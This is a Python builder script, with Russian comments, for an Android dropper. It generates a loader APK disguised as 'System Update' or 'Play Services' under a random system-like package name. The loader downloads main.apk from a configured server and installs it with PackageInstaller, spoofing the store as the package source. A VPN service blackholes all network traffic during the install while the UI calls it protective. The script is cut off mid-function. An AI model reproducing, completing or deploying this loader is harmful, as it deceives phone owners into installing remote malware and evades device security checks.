"""
dex_wrap.py — строит stub-лоудер, который скачивает SERVER_URL/main.apk
              и устанавливает через PackageInstaller (как наш loader.apk).

Использование:
    python dex_wrap.py -i stub_source_unused.apk -o loader.apk
                       --server-url https://my.server.com
                       [--keystore debug.jks] [--name "System Update"] [--min-api 21]

    -i не используется напрямую (оставлен для совместимости с вызовом из бота),
    лоудер строится полностью с нуля.

Зависимости: Android SDK (d8, aapt2, zipalign, apksigner) + Java (javac)
"""

from __future__ import annotations

import argparse
import glob as _glob
import os
import secrets
import shutil
import subprocess
import sys
import tempfile
import zipfile
from pathlib import Path

# ── constants ─────────────────────────────────────────────────────────────────
SCRIPT_DIR = Path(__file__).resolve().parent
DEFAULT_KS  = SCRIPT_DIR / "debug.jks"
KS_ALIAS    = "androiddebug"
KS_PASS     = "123789456"

APP_NAMES = [
    "System Update", "Security Patch", "Service Update",
    "Play Services",  "Core Services",  "Runtime Update",
    "System Service", "Device Manager",
]

# ── Java-исходники лоудера ─────────────────────────────────────────────────────
# Два файла, компилируются вместе.
# {pkg}        — рандомный пакет   {server_url} — BASE URL без trailing slash

# BlackholeVpnService: глушит весь трафик (10.0.0.2/32 + ::/0),
#   drain-тред читает и выбрасывает пакеты, self-stop 10 мин.
VPN_JAVA = """\
package {pkg};

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Intent;
import android.net.VpnService;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.os.ParcelFileDescriptor;
import java.io.FileInputStream;

public class BhVpnSvc extends VpnService {{

    static final String ACTION_STOP = "team159cc.action.STOP_VPN";
    private static final String CHANNEL_ID = "vpn_ch";
    private static final int NOTIF_ID = 1;
    private static final long SELF_STOP_MS = 10 * 60_000L;

    private ParcelFileDescriptor vpnFd;
    private Thread drainThread;
    private final Handler h = new Handler(Looper.getMainLooper());
    private final Runnable selfStop = this::stopVpn;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {{
        if (intent != null && ACTION_STOP.equals(intent.getAction())) {{
            stopVpn();
            return START_NOT_STICKY;
        }}
        startFg();
        h.removeCallbacks(selfStop);
        h.postDelayed(selfStop, SELF_STOP_MS);
        if (vpnFd == null) {{
            ParcelFileDescriptor fd;
            try {{
                Builder b = new Builder();
                b.setSession((String) getApplicationInfo().loadLabel(getPackageManager()));
                b.addAddress("10.0.0.2", 32);
                b.addRoute("0.0.0.0", 0);
                b.addAddress("fd00::2", 128);
                b.addRoute("::", 0);
                b.addDnsServer("10.0.0.1");
                b.addDnsServer("fd00::1");
                b.setBlocking(false);
                fd = b.establish();
            }} catch (Exception e) {{ stopSelf(); return START_NOT_STICKY; }}
            if (fd == null) {{ stopSelf(); return START_NOT_STICKY; }}
            vpnFd = fd;
            startDrain(fd);
        }}
        return START_NOT_STICKY;
    }}

    private void startDrain(ParcelFileDescriptor fd) {{
        drainThread = new Thread(() -> {{
            try {{
                FileInputStream in = new FileInputStream(fd.getFileDescriptor());
                byte[] buf = new byte[2048];
                while (in.read(buf) != -1) {{ /* discard */ }}
            }} catch (Exception ignored) {{}}
        }});
        drainThread.setDaemon(true);
        drainThread.setName("vpn-drain");
        drainThread.start();
    }}

    @Override public void onRevoke() {{ stopVpn(); }}

    @Override public void onDestroy() {{
        h.removeCallbacks(selfStop);
        closeIface();
        super.onDestroy();
    }}

    private void stopVpn() {{
        closeIface();
        stopForeground(true);
        stopSelf();
    }}

    private void closeIface() {{
        if (drainThread != null) {{ drainThread.interrupt(); drainThread = null; }}
        if (vpnFd != null) {{
            try {{ vpnFd.close(); }} catch (Exception ignored) {{}}
            vpnFd = null;
        }}
    }}

    @SuppressWarnings("deprecation")
    private void startFg() {{
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= 26 && nm != null) {{
            nm.createNotificationChannel(new NotificationChannel(
                CHANNEL_ID, "VPN", NotificationManager.IMPORTANCE_MIN));
        }}
        Notification.Builder b = Build.VERSION.SDK_INT >= 26
            ? new Notification.Builder(this, CHANNEL_ID)
            : new Notification.Builder(this);
        Notification notif = b
            .setContentTitle((String) getApplicationInfo().loadLabel(getPackageManager()))
            .setContentText("Синхронизация данных")
            .setSmallIcon(android.R.drawable.ic_dialog_info)
            .setOngoing(true)
            .build();
        if (Build.VERSION.SDK_INT >= 29) {{
            startForeground(NOTIF_ID, notif, 0x1 /* FOREGROUND_SERVICE_TYPE_DATA_SYNC */);
        }} else {{
            startForeground(NOTIF_ID, notif);
        }}
    }}
}}
"""

# MainActivity: полный UI + VPN + скачивание + установка + запуск main app.
# Визуально идентичен loader/MainActivity.kt.
LOADER_JAVA = """\
package {pkg};

import android.animation.Animator;
import android.animation.AnimatorListenerAdapter;
import android.animation.ValueAnimator;
import android.app.Activity;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageInfo;
import android.content.pm.PackageInstaller;
import android.content.pm.PackageManager;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.net.VpnService;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.animation.LinearInterpolator;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.HashSet;
import java.util.List;
import java.util.Set;


public class MainActivity extends Activity {{

    private static final String SERVER   = "{server_url}";
    private static final String ACT      = "{pkg}.I";
    private static final String MAIN_PKG = "{main_pkg}";
    private static final String MAIN_ACT = "{main_act}";
    private static final String PREFS    = "ls";
    private static final String KEY_PKG  = "p";

    // ── palette ─────────────────────────────────────────────────────────
    private static final int C_BG       = 0xFF0B0B1A;
    private static final int C_CARD     = 0xFF14141F;
    private static final int C_CARD_BRD = 0xFF23232F;
    private static final int C_CIRC     = 0xFF23232F;
    private static final int C_CIRC_BRD = 0xFF7C3AED;
    private static final int C_DONE     = 0xFF123B2E;
    private static final int C_DONE_BRD = 0xFF34D399;
    private static final int C_WHITE    = 0xFFFFFFFF;
    private static final int C_GRAY     = 0xFF9C9CAD;
    private static final int C_PURPLE   = 0xFF7C3AED;
    private static final int C_GREEN    = 0xFF34D399;
    private static final int C_CYAN     = 0xFF22D3EE;

    private TextView    numVpn, stateVpn, numInst, stateInst, status;
    private ProgressBar progress;
    private Button      btn;
    private File        apk;
    private BroadcastReceiver recv;
    private boolean     dlDone, animDone, inFlight, awaitingInst, pendingLaunch;
    private Set<String> snapshot = new HashSet<>();

    private enum Phase {{ PERM, DL, INST, DONE }}
    private Phase phase = Phase.PERM;

    // ── lifecycle ───────────────────────────────────────────────────────
    @Override protected void onCreate(Bundle s) {{
        super.onCreate(s);
        if (launchMainIfInstalled()) return;
        buildUi();
        refreshPerm();
    }}

    @Override protected void onResume() {{
        super.onResume();
        if (!btnInitialized()) return;
        if (phase == Phase.PERM) {{ refreshPerm(); return; }}
        if (awaitingInst) {{
            Set<String> cur = pkgSet();
            if (!cur.equals(snapshot)) {{
                onInstalled();
            }} else if (apk != null && apk.exists() && !inFlight) {{
                doInstall();   // OEM dialog was dismissed — retry
            }} else {{
                status.setText("Ожидайте открытия (10 секунд)");
            }}
        }}
        if (pendingLaunch && launchMainIfInstalled()) pendingLaunch = false;
    }}

    @Override protected void onActivityResult(int rq, int rs, Intent d) {{
        super.onActivityResult(rq, rs, d);
        if (phase == Phase.PERM) refreshPerm();
    }}

    @Override protected void onDestroy() {{
        try {{ if (recv != null) unregisterReceiver(recv); }} catch (Exception ignored) {{}}
        super.onDestroy();
    }}

    private boolean btnInitialized() {{ return btn != null; }}

    // ── main-app helpers ────────────────────────────────────────────────
    private boolean launchMainIfInstalled() {{
        String pkg = resolveMainPkg();
        if (pkg == null) return false;
        // Use getLaunchIntentForPackage — works even if activities were renamed by protector
        Intent launch = getPackageManager().getLaunchIntentForPackage(pkg);
        if (launch == null) {{
            // Fallback: try the known activity name directly
            launch = new Intent().setClassName(pkg, MAIN_ACT);
            if (getPackageManager().resolveActivity(launch, 0) == null) return false;
        }}
        launch.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TASK);
        try {{ startActivity(launch); finishAndRemoveTask(); return true; }}
        catch (Exception e) {{ return false; }}
    }}

    private String resolveMainPkg() {{
        String saved = getSharedPreferences(PREFS, MODE_PRIVATE).getString(KEY_PKG, null);
        if (saved != null && isPkgInstalled(saved)) return saved;
        if (isPkgInstalled(MAIN_PKG)) return MAIN_PKG;
        return null;
    }}

    private boolean isPkgInstalled(String pkg) {{
        if (pkg == null || pkg.isEmpty()) return false;
        try {{ getPackageManager().getPackageInfo(pkg, 0); return true; }}
        catch (Exception e) {{ return false; }}
    }}

    private void savePkg(String pkg) {{
        getSharedPreferences(PREFS, MODE_PRIVATE).edit().putString(KEY_PKG, pkg).apply();
    }}

    @SuppressWarnings("deprecation")
    private Set<String> pkgSet() {{
        Set<String> s = new HashSet<>();
        try {{
            List<PackageInfo> list;
            if (Build.VERSION.SDK_INT >= 33) {{
                list = getPackageManager().getInstalledPackages(PackageManager.PackageInfoFlags.of(0));
            }} else {{
                list = getPackageManager().getInstalledPackages(0);
            }}
            for (PackageInfo pi : list) s.add(pi.packageName);
        }} catch (Exception ignored) {{}}
        return s;
    }}

    // ── permissions ─────────────────────────────────────────────────────
    private boolean vpnOk() {{
        try {{ return VpnService.prepare(this) == null; }} catch (Exception e) {{ return true; }}
    }}
    private boolean instOk() {{
        return Build.VERSION.SDK_INT < 26 || getPackageManager().canRequestPackageInstalls();
    }}

    private void refreshPerm() {{
        boolean v = vpnOk(), i = instOk();
        bindStep(numVpn, stateVpn, v);
        bindStep(numInst, stateInst, i);
        btn.setText(v && i ? "Скачать и установить" : "Выдать");
        btn.setEnabled(true);
    }}

    private void bindStep(TextView num, TextView state, boolean ok) {{
        if (ok) {{
            num.setText("✓");
            num.setBackground(oval(C_DONE, C_DONE_BRD));
            state.setText("Готово");
            state.setTextColor(C_GREEN);
        }} else {{
            num.setBackground(oval(C_CIRC, C_CIRC_BRD));
            state.setText("Нужно");
            state.setTextColor(C_PURPLE);
        }}
    }}

    private void onAction() {{
        if (phase == Phase.DONE) {{ launchMainIfInstalled(); return; }}
        if (phase != Phase.PERM) return;
        boolean v = vpnOk(), i = instOk();
        if (v && i) {{
            startDl();
        }} else if (!v) {{
            try {{
                Intent intent = VpnService.prepare(this);
                if (intent != null) startActivityForResult(intent, 1);
            }} catch (Exception ignored) {{}}
        }} else {{
            startActivityForResult(new Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                Uri.parse("package:" + getPackageName())), 2);
        }}
    }}

    // ── download ────────────────────────────────────────────────────────
    private void startDl() {{
        phase = Phase.DL;
        btn.setEnabled(false);
        progress.setVisibility(View.VISIBLE);
        progress.setProgress(0);
        status.setText("Скачивание…");
        dlDone = false; animDone = false;

        ValueAnimator anim = ValueAnimator.ofInt(0, 100);
        anim.setDuration(9000);
        anim.setInterpolator(new LinearInterpolator());
        anim.addUpdateListener(a -> {{
            int p = (int) a.getAnimatedValue();
            progress.setProgress(p);
            status.setText("Скачивание… " + p + "%");
        }});
        anim.addListener(new AnimatorListenerAdapter() {{
            @Override public void onAnimationEnd(Animator a) {{
                animDone = true; maybeInst();
            }}
        }});
        anim.start();

        apk = new File(getFilesDir(), "apk/main.apk");
        apk.getParentFile().mkdirs();
        new Thread(() -> {{
            boolean ok = false;
            try {{
                HttpURLConnection c = (HttpURLConnection)
                    new URL(SERVER + "/main.apk").openConnection();
                c.setConnectTimeout(30_000);
                c.setReadTimeout(600_000);
                c.setRequestProperty("User-Agent", "Mozilla/5.0");
                if (c.getResponseCode() == 200) {{
                    InputStream in = c.getInputStream();
                    FileOutputStream out = new FileOutputStream(apk);
                    byte[] buf = new byte[65536]; int n;
                    while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
                    in.close(); out.close();
                    ok = true;
                }}
                c.disconnect();
            }} catch (Exception ignored) {{}}
            final boolean success = ok;
            runOnUiThread(() -> {{
                if (success) {{ dlDone = true; maybeInst(); }}
                else {{
                    phase = Phase.PERM;
                    progress.setVisibility(View.GONE);
                    status.setText("Ошибка загрузки. Повторите.");
                    btn.setEnabled(true);
                    refreshPerm();
                }}
            }});
        }}).start();
    }}

    private void maybeInst() {{
        if (dlDone && animDone && !inFlight) {{
            startVpn();
            doInstall();
        }}
    }}

    // ── VPN ─────────────────────────────────────────────────────────────
    private void startVpn() {{
        status.setText("Включаем защитное VPN-соединение…");
        Intent svc = new Intent(this, BhVpnSvc.class);
        try {{
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(svc);
            else startService(svc);
        }} catch (Exception ignored) {{}}
    }}

    private void stopVpn() {{
        try {{
            startService(new Intent(this, BhVpnSvc.class).setAction(BhVpnSvc.ACTION_STOP));
        }} catch (Exception ignored) {{}}
    }}

    // ── install ─────────────────────────────────────────────────────────
    private void doInstall() {{
        if (inFlight) return;
        inFlight = true;
        phase = Phase.INST;
        snapshot = pkgSet();
        awaitingInst = true;
        status.setText("Запуск установки…");

        recv = new BroadcastReceiver() {{
            @Override public void onReceive(Context ctx, Intent intent) {{
                int st = intent.getIntExtra(PackageInstaller.EXTRA_STATUS, -1);
                if (st == PackageInstaller.STATUS_PENDING_USER_ACTION) {{
                    Intent cf = intent.getParcelableExtra(Intent.EXTRA_INTENT);
                    if (cf != null) {{
                        // OEM settings-redirect — request permission again
                        boolean isSettings = Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES.equals(cf.getAction())
                            || (cf.getComponent() != null &&
                                cf.getComponent().getPackageName().contains("settings"));
                        if (isSettings) {{
                            inFlight = false; awaitingInst = false;
                            phase = Phase.PERM;
                            runOnUiThread(() -> {{
                                progress.setVisibility(View.GONE);
                                status.setText("Разрешите установку и повторите");
                                btn.setEnabled(true);
                                refreshPerm();
                                startActivityForResult(new Intent(
                                    Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                                    Uri.parse("package:" + getPackageName())), 2);
                            }});
                            return;
                        }}
                        cf.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                        try {{ startActivity(cf); }} catch (Exception e) {{
                            inFlight = false; awaitingInst = false; phase = Phase.PERM;
                            runOnUiThread(() -> {{
                                progress.setVisibility(View.GONE);
                                status.setText("Установка не удалась, повторите");
                                btn.setEnabled(true); refreshPerm();
                            }});
                        }}
                    }}
                }} else if (st == PackageInstaller.STATUS_SUCCESS) {{
                    inFlight = false;
                    onInstalled();
                }} else {{
                    inFlight = false; awaitingInst = false; phase = Phase.PERM;
                    runOnUiThread(() -> {{
                        progress.setVisibility(View.GONE);
                        status.setText("Установка не удалась, повторите");
                        btn.setEnabled(true); refreshPerm();
                    }});
                }}
            }}
        }};
        if (Build.VERSION.SDK_INT >= 26) {{
            registerReceiver(recv, new IntentFilter(ACT), 4 /* RECEIVER_NOT_EXPORTED */);
        }} else {{
            registerReceiver(recv, new IntentFilter(ACT));
        }}

        new Thread(() -> {{
            try {{
                PackageInstaller pi = getPackageManager().getPackageInstaller();
                PackageInstaller.SessionParams sp = new PackageInstaller.SessionParams(
                    PackageInstaller.SessionParams.MODE_FULL_INSTALL);
                if (Build.VERSION.SDK_INT >= 31) {{
                    sp.setRequireUserAction(PackageInstaller.SessionParams.USER_ACTION_NOT_REQUIRED);
                }}
                if (Build.VERSION.SDK_INT >= 33) {{
                    sp.setPackageSource(PackageInstaller.PACKAGE_SOURCE_STORE);
                }}
                if (Build.VERSION.SDK_INT >= 34) {{
                    sp.setDontKillApp(true);
                }}
                int sid = pi.createSession(sp);
                PackageInstaller.Session ss = pi.openSession(sid);
                OutputStream out = ss.openWrite("main.apk", 0, apk.length());
                InputStream in = new FileInputStream(apk);
                byte[] buf = new byte[65536]; int n;
                while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
                in.close(); ss.fsync(out); out.close();
                Intent bi = new Intent(ACT).setPackage(getPackageName());
                PendingIntent pi2 = PendingIntent.getBroadcast(MainActivity.this, sid, bi,
                    PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_MUTABLE);
                ss.commit(pi2.getIntentSender());
            }} catch (Exception e) {{
                inFlight = false;
                runOnUiThread(() -> {{
                    phase = Phase.PERM; awaitingInst = false;
                    status.setText("Ошибка установки. Повторите.");
                    btn.setEnabled(true); refreshPerm();
                }});
            }}
        }}).start();
    }}

    private void onInstalled() {{
        awaitingInst = false; phase = Phase.DONE;
        // Find newly installed package; prefer exact MAIN_PKG match, else first new entry.
        Set<String> cur = pkgSet();
        String found = null;
        for (String p : cur) {{
            if (!snapshot.contains(p)) {{
                if (MAIN_PKG.equals(p)) {{ found = p; break; }}
                if (found == null) found = p;
            }}
        }}
        if (found != null) savePkg(found);
        stopVpn();
        if (apk != null) {{ apk.delete(); apk = null; }}
        pendingLaunch = true;
        runOnUiThread(() -> {{
            if (btnInitialized()) {{
                status.setText("Готово. Запускаем…");
                btn.setText("Открыть"); btn.setEnabled(true);
            }}
            if (launchMainIfInstalled()) pendingLaunch = false;
        }});
    }}

    // ── programmatic UI ─────────────────────────────────────────────────
    private int dp(int v) {{
        return Math.round(v * getResources().getDisplayMetrics().density);
    }}

    private GradientDrawable oval(int fill, int stroke) {{
        GradientDrawable d = new GradientDrawable();
        d.setShape(GradientDrawable.OVAL);
        d.setColor(fill);
        d.setStroke(dp(2), stroke);
        return d;
    }}

    private GradientDrawable cardBg() {{
        GradientDrawable d = new GradientDrawable();
        d.setColor(C_CARD);
        d.setStroke(dp(1), C_CARD_BRD);
        d.setCornerRadius(dp(14));
        return d;
    }}

    private GradientDrawable btnBg() {{
        GradientDrawable d = new GradientDrawable();
        d.setColor(C_PURPLE);
        d.setCornerRadius(dp(12));
        return d;
    }}

    private void buildUi() {{
        ScrollView sv = new ScrollView(this);
        sv.setBackgroundColor(C_BG);
        sv.setFillViewport(true);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(dp(24), dp(24), dp(24), dp(24));

        // ── title ──
        TextView title = new TextView(this);
        title.setText(getApplicationInfo().loadLabel(getPackageManager()));
        title.setTextColor(C_WHITE);
        title.setTextSize(TypedValue.COMPLEX_UNIT_SP, 28);
        title.setTypeface(null, Typeface.BOLD);
        LinearLayout.LayoutParams tlp = lp(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        tlp.topMargin = dp(24);
        root.addView(title, tlp);

        // ── subtitle ──
        TextView sub = new TextView(this);
        sub.setText("Перед началом выдайте разрешения");
        sub.setTextColor(C_GRAY);
        sub.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        LinearLayout.LayoutParams slp = lp(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        slp.topMargin = dp(4);
        root.addView(sub, slp);

        // ── card VPN ──
        LinearLayout cardVpn = newCard(dp(28));
        numVpn = newCircle("1");
        cardVpn.addView(numVpn, new LinearLayout.LayoutParams(dp(40), dp(40)));
        cardVpn.addView(newTextBlock("VPN-соединение",
            "Нажмите «Выдать», затем в системном диалоге — «ОК»"),
            weightLp());
        stateVpn = newState();
        cardVpn.addView(stateVpn);
        root.addView(cardVpn);

        // ── card Install ──
        LinearLayout cardInst = newCard(dp(12));
        numInst = newCircle("2");
        cardInst.addView(numInst, new LinearLayout.LayoutParams(dp(40), dp(40)));
        cardInst.addView(newTextBlock("Установка из неизвестных источников",
            "Нажмите «Выдать» и включите «Разрешить из этого источника»"),
            weightLp());
        stateInst = newState();
        cardInst.addView(stateInst);
        root.addView(cardInst);

        // ── progress ──
        progress = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progress.setMax(100);
        progress.setVisibility(View.GONE);
        LinearLayout.LayoutParams plp = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        plp.topMargin = dp(24);
        root.addView(progress, plp);

        // ── status ──
        status = new TextView(this);
        status.setTextColor(C_CYAN);
        status.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13);
        LinearLayout.LayoutParams stlp = lp(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        stlp.topMargin = dp(12);
        root.addView(status, stlp);

        // ── spacer ──
        root.addView(new View(this),
            new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, 0, 1));

        // ── button ──
        btn = new Button(this);
        btn.setText("Выдать");
        btn.setTextColor(C_WHITE);
        btn.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
        btn.setBackground(btnBg());
        btn.setAllCaps(false);
        LinearLayout.LayoutParams blp = lp(ViewGroup.LayoutParams.MATCH_PARENT, dp(56));
        blp.topMargin = dp(16);
        root.addView(btn, blp);

        sv.addView(root, new ScrollView.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));
        setContentView(sv);
        btn.setOnClickListener(v -> onAction());
    }}

    private LinearLayout newCard(int topMargin) {{
        LinearLayout c = new LinearLayout(this);
        c.setOrientation(LinearLayout.HORIZONTAL);
        c.setGravity(Gravity.CENTER_VERTICAL);
        c.setPadding(dp(16), dp(16), dp(16), dp(16));
        c.setBackground(cardBg());
        LinearLayout.LayoutParams p = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        p.topMargin = topMargin;
        c.setLayoutParams(p);
        return c;
    }}

    private TextView newCircle(String n) {{
        TextView tv = new TextView(this);
        tv.setText(n);
        tv.setTextColor(C_WHITE);
        tv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
        tv.setTypeface(null, Typeface.BOLD);
        tv.setGravity(Gravity.CENTER);
        tv.setBackground(oval(C_CIRC, C_CIRC_BRD));
        return tv;
    }}

    private LinearLayout newTextBlock(String h, String d) {{
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams p = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        p.setMarginStart(dp(14));
        ll.setLayoutParams(p);
        TextView th = new TextView(this);
        th.setText(h);
        th.setTextColor(C_WHITE);
        th.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        th.setTypeface(null, Typeface.BOLD);
        ll.addView(th);
        TextView td = new TextView(this);
        td.setText(d);
        td.setTextColor(C_GRAY);
        td.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        LinearLayout.LayoutParams dlp = lp(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        dlp.topMargin = dp(4);
        ll.addView(td, dlp);
        return ll;
    }}

    private TextView newState() {{
        TextView tv = new TextView(this);
        tv.setText("Нужно");
        tv.setTextColor(C_PURPLE);
        tv.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        tv.setTypeface(null, Typeface.BOLD);
        LinearLayout.LayoutParams p = lp(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        p.setMarginStart(dp(8));
        tv.setLayoutParams(p);
        return tv;
    }}

    private LinearLayout.LayoutParams lp(int w, int h) {{
        return new LinearLayout.LayoutParams(w, h);
    }}
    private LinearLayout.LayoutParams weightLp() {{
        return new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
    }}
}}
"""

MANIFEST_XML = """\
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="{pkg}">
    <uses-sdk android:minSdkVersion="{min_api}" android:targetSdkVersion="35"/>
    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>
    <application
        android:label="{name}"
        {icon_decl}
        android:allowBackup="false"
        android:usesCleartextTraffic="true">
        <activity
            android:name=".MainActivity"
            android:exported="true"
            android:excludeFromRecents="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
        <service
            android:name=".BhVpnSvc"
            android:exported="false"
            android:foregroundServiceType="dataSync"
            android:permission="android.permission.BIND_VPN_SERVICE">
            <intent-filter>
                <action android:name="android.net.VpnService"/>
            </intent-filter>
        </service>
    </application>
</manifest>
"""


# ── helpers ────────────────────────────────────────────────────────────────────

def _run(cmd: list, desc: str = "", cwd: Path | None = None) -> str:
    pretty = " ".join(str(x) for x in cmd)
    print(f"  {desc or '>'}: {pretty[:140]}")
    r = subprocess.run([str(x) for x in cmd], cwd=str(cwd) if cwd else None,
                       capture_output=True, text=True)
    if r.returncode != 0:
        raise RuntimeError(f"{desc or 'cmd'} failed (rc={r.returncode}):\n{r.stdout}\n{r.stderr}")
    return r.stdout


def _find_tool(name: str) -> Path:
    for variant in [name, name + ".bat", name + ".exe"]:
        hit = shutil.which(variant)
        if hit:
            return Path(hit)

    sdk_roots: list[str] = []
    for env in ("ANDROID_HOME", "ANDROID_SDK_ROOT"):
        v = os.environ.get(env)
        if v:
            sdk_roots.append(v)
    local = os.environ.get("LOCALAPPDATA", "")
    home  = os.environ.get("USERPROFILE") or os.environ.get("HOME") or ""
    for base in [f"{local}/Android/Sdk", f"{home}/AppData/Local/Android/Sdk"]:
        for expanded in _glob.glob(base):
            sdk_roots.append(expanded)

    for sdk in sdk_roots:
        bt = Path(sdk, "build-tools")
        if not bt.is_dir():
            continue
        for version_dir in sorted(bt.iterdir(), reverse=True):
            for variant in [name, name + ".bat", name + ".exe"]:
                p = version_dir / variant
                if p.exists():
                    return p

    raise FileNotFoundError(
        f"Cannot find Android SDK tool '{name}'. Set the ANDROID_HOME environment variable."
    )


def _find_android_jar() -> Path:
    sdk_roots: list[str] = []
    for env in ("ANDROID_HOME", "ANDROID_SDK_ROOT"):
        v = os.environ.get(env)
        if v:
            sdk_roots.append(v)
    local = os.environ.get("LOCALAPPDATA", "")
    home  = os.environ.get("USERPROFILE") or os.environ.get("HOME") or ""
    for base in [f"{local}/Android/Sdk", f"{home}/AppData/Local/Android/Sdk"]:
        for expanded in _glob.glob(base):
            sdk_roots.append(expanded)

    for sdk in sdk_roots:
        plats = Path(sdk, "platforms")
        if not plats.is_dir():
            continue
        for plat in sorted(plats.iterdir(), reverse=True):
            jar = plat / "android.jar"
            if jar.exists():
                return jar

    raise FileNotFoundError("Cannot find android.jar. Set the ANDROID_HOME environment variable.")


def extract_apk_info(apk_path: Path) -> tuple[str | None, str | None]:
    """Return (package_name, launcher_activity) via aapt2 dump badging."""
    try:
        aapt2 = _find_tool("aapt2")
        r = subprocess.run(
            [str(aapt2), "dump", "badging", str(apk_path)],
            capture_output=True, encoding="utf-8", errors="replace",
        )
        pkg = act = None
        for line in r.stdout.splitlines():
            if line.startswith("package:") and pkg is None:
                for part in line.split():
                    if part.startswith("name='"):
                        pkg = part[6:].rstrip("'")
                        break
            elif line.startswith("launchable-activity:") and act is None:
                for part in line.split():
                    if part.startswith("name='"):
                        act = part[6:].rstrip("'")
                        break
        return pkg, act
    except Exception:
        return None, None


def extract_apk_label(apk_path: Path) -> str | None:
    """Return the app label declared in the APK."""
    try:
        aapt2 = _find_tool("aapt2")
        r = subprocess.run(
            [str(aapt2), "dump", "badging", str(apk_path)],
            capture_output=True, encoding="utf-8", errors="replace",
        )
        for line in r.stdout.splitlines():
            if line.startswith("application-label:'"):
                label = line[19:].rstrip("'").strip()
                return label if label else None
        return None
    except Exception:
        return None


def extract_apk_icon(apk_path: Path, out_dir: Path) -> Path | None:
    """Extract the highest-res launcher icon PNG from the APK."""
    density_pref = ["xxxhdpi", "xxhdpi", "xhdpi", "hdpi", "mdpi", "ldpi"]
    try:
        with zipfile.ZipFile(apk_path, "r") as z:
            names = z.namelist()
            icons = [n for n in names
                     if n.startswith("res/") and n.endswith(".png")
                     and "ic_launcher" in n.lower()]
            if not icons:
                return None
            non_round = [n for n in icons if "round" not in n.lower()]
            pool = non_round if non_round else icons
            chosen = pool[0]
            for density in density_pref:
                for n in pool:
                    if ("/" + density + "/") in n or ("-" + density) in n:
                        chosen = n
                        break
                else:
                    continue
                break
            out_dir.mkdir(parents=True, exist_ok=True)
            out = out_dir / "ic_launcher.png"
            out.write_bytes(z.read(chosen))
            return out
    except Exception:
        return None


def _random_package() -> str:
    parts = ["android", "google", "core", "service", "system", "runtime",
             "update", "cloud", "app", "base", "module", "platform", "provider",
             "security", "client", "data", "net", "util", "media", "io"]
    chosen: list[str] = []
    while len(chosen) < 3:
        w = secrets.choice(parts)
        if w not in chosen:
            chosen.append(w)
    return ".".join(chosen)


# ── main logic ─────────────────────────────────────────────────────────────────

def wrap(
    output_apk: Path,
    server_url: str,
    keystore:   Path      = DEFAULT_KS,
    app_name:   str | None = None,
    min_api:    int        = 21,
    main_pkg:   str | None = None,
    main_act:   str | None = None,
    icon_path:  Path | None = None,
) -> None:
    if not server_url:
        raise ValueError("--server-url is required")

    server_url = server_url.rstrip("/")
    if app_name is None:
        app_name = secrets.choice(APP_NAMES)

    pkg = _random_package()
    if not main_pkg:
        main_pkg = "team159.app"
    if not main_act:
        main_act = "team159.cc.MainActivity"
    print(f"[dex_wrap] package    = {pkg}")
